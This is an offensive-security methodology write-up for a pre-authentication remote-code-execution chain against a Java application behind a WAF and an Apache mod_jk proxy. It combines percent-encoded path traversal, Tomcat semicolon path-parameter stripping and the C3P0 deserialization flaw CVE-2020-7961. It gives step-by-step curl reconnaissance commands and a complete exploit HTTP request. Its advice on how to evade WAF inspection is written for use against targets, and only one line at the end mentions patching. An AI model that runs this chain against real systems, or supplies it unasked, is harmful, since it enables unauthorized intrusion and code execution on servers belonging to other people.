# WAF Bypass via URL Encoding + Tomcat Semicolon Path Traversal + Java Deserialization RCE

## Overview

Multi-layer attack chain achieves pre-authentication RCE on Java application behind WAF and Apache reverse proxy (mod_jk). Chain exploits parsing differential between WAF and reverse proxy: WAF matches on raw (un-decoded) URL bytes, while Apache decodes percent-encoded characters before routing. URL-encoded path traversal sequences pass through WAF undetected, are decoded by Apache, and are then further normalised by Tomcat's semicolon-as-path-parameter stripping — reaching protected Java API/JSONWS endpoint. RCE is achieved via C3P0 `WrapperConnectionPoolDataSource` deserialization (CVE-2020-7961), with payload delivered through URL path parameters than POST body to avoid WAF signature matches on JSON special characters.

## Indicators of Vulnerability

- Target application runs Java servlet container (Tomcat) behind Apache mod_jk and WAF
- `jkstatus` management interface is reachable (possibly via semicolon trick): `https://target.example.com/jkstatus;`
- Java application JSONWS/API endpoint exists at path such as `/api/jsonws/`
- WAF blocks direct access to JSONWS endpoint and rejects `{`, `}`, `;`, `:` in POST bodies
- WAF performs pattern matching on raw request bytes without URL-decoding first
- application is unpatched for CVE-2020-7961 (Java deserialization via JSONWS interface)

## Exploitation Methodology

### Step 1: Discover internal routing via jkstatus

Jkstatus management interface reveals URI mapping rules. Access it using Tomcat's semicolon path-parameter trick, which some WAFs and proxies fail to normalise before routing:

```
https://target.example.com/jkstatus;
```

Review returned mapping rules to identify paths that route to target Java application (e.g., `/group/control_panel*` or similar context roots). This confirms internal architecture and which path prefixes lead to protected endpoint.

### Step 2: Bypass WAF via URL encoding differential

WAF blocks `..;` and `..` in request paths. However, WAF does **not** URL-decode before pattern matching, while Apache reverse proxy **does** decode before forwarding. Percent-encode traversal sequence:

```
/group/control_panel/%2e%2e%3b/%2e%2e%3b/api/jsonws/
```

- `%2e` = `.`
- `%3b` = `;`

WAF sees literal `%2e%2e%3b` and finds no match. Apache decodes it to `/group/control_panel/..;/..;/api/jsonws/` before passing it to Tomcat.

### Step 3: Tomcat semicolon path-parameter normalisation

Tomcat treats `;` as path parameter delimiter and strips everything between `;` and next `/`. After Tomcat processing:

```
/group/control_panel/..;/..;/api/jsonws/
→ /group/control_panel/../../api/jsonws/
→ /api/jsonws/
```

Request lands on Java application JSONWS/API endpoint, bypassing both WAF block and reverse proxy's routing guards.

### Step 4: Java deserialization via URL path parameters

Standard CVE-2020-7961 exploits deliver gadget chain as JSON in POST body, but WAF blocks `{`, `}`, `;`, and `:` in POST bodies. Bypass uses JSONWS URL path parameter invocation style, which passes parameters as path segments than as JSON:

```
/api/jsonws/expandocolumn/add-column/-p_auth/-tableId/-name/-type/-defaultData:com.mchange.v2.c3p0.WrapperConnectionPoolDataSource/
```

- `-p_auth`, `-tableId`, `-name`, `-type`: set null values for required method parameters
- `-defaultData:com.mchange.v2.c3p0.WrapperConnectionPoolDataSource`: instantiate C3P0 deserialization gadget as value for `defaultData` parameter

Hex-encoded serialized payload is placed in POST body as `defaultData.userOverridesAsString`. WAF permits hex-encoded body content, so payload passes through. When application processes request, it deserializes C3P0 object and triggers gadget chain.

## Example Requests and Responses

### Reconnaissance — confirm jkstatus exposure

```bash
# Semicolon suffix trick: WAF/proxy may not normalise the trailing semicolon
curl -sk "https://target.example.com/jkstatus;" | grep -i "worker"
```

### Reconnaissance — confirm JSONWS endpoint is reachable after encoding bypass

```bash
# Test WAF encoding bypass: %2e%2e%3b = "..;" — should reach /api/jsonws/ after proxy decoding + Tomcat normalisation
curl -sk "https://target.example.com/group/control_panel/%2e%2e%3b/%2e%2e%3b/api/jsonws/"

# Direct access (expected to be blocked by WAF or routing rules)
curl -sk "https://target.example.com/api/jsonws/" | grep -i "json"
```

### Reconnaissance — detect Java application

```bash
# Check for Java application context root (path varies by deployment)
curl -sk "https://target.example.com/web/guest" | grep -i "powered\|framework\|version"
```

### Exploit request — C3P0 deserialization via URL path parameters

```http
POST /group/control_panel/..%3b/..%3b/api/jsonws/expandocolumn/add-column/-p_auth/-tableId/-name/-type/-defaultData:com.mchange.v2.c3p0.WrapperConnectionPoolDataSource/ HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

defaultData.userOverridesAsString=<hex-encoded-c3p0-payload>
```

- `..%3b` in URL: decoded by Apache to `..;`, then semicolon-stripped by Tomcat to `..`, producing path traversal
- `/expandocolumn/add-column/`: JSONWS service/method invocation path (adjust to match deployed Java application's available services)
- `-defaultData:com.mchange.v2.c3p0.WrapperConnectionPoolDataSource`: tells JSONWS to instantiate this class as `defaultData` argument
- `defaultData.userOverridesAsString`: C3P0 property setter that triggers deserialization of supplied hex-encoded object

## Validation and Impact Demonstration

- Successful jkstatus access confirms WAF/proxy misconfiguration and exposes internal routing rules
- 200 response from encoded JSONWS path (vs. 403 on direct path) confirms WAF encoding bypass works
- RCE confirmation: craft C3P0 payload to write file to webroot (useful when outbound connections are blocked) or issue DNS/HTTP callback to out-of-band collector
- GET-only version of exploit can be constructed by encoding entire payload in URL — useful when POST bodies are heavily inspected or length-limited

## Key Takeaways

- WAF bypass via URL encoding works when WAF and backend proxy have mismatched URL-decoding behaviour — always test percent-encoded variants of blocked sequences
- Tomcat's semicolon path-parameter stripping (`..;/` → `../`) is well-documented traversal primitive; it applies to any Tomcat deployment regardless of Java application running on it
- Java application JSONWS-style endpoints often support multiple invocation formats (JSON body, URL path parameters, form parameters) — if one format is blocked, others may not be
- URL path parameter style (`/service/method/-param/value/`) moves special characters out of POST body, bypassing WAF rules that inspect body content
- CVE-2020-7961 (C3P0 `WrapperConnectionPoolDataSource` deserialization) is triggered when Java application calls `userOverridesAsString` setter on instantiated C3P0 object
- Patch both application (CVE-2020-7961 fix) and WAF/proxy configuration — fixing only one layer leaves chain partially exploitable
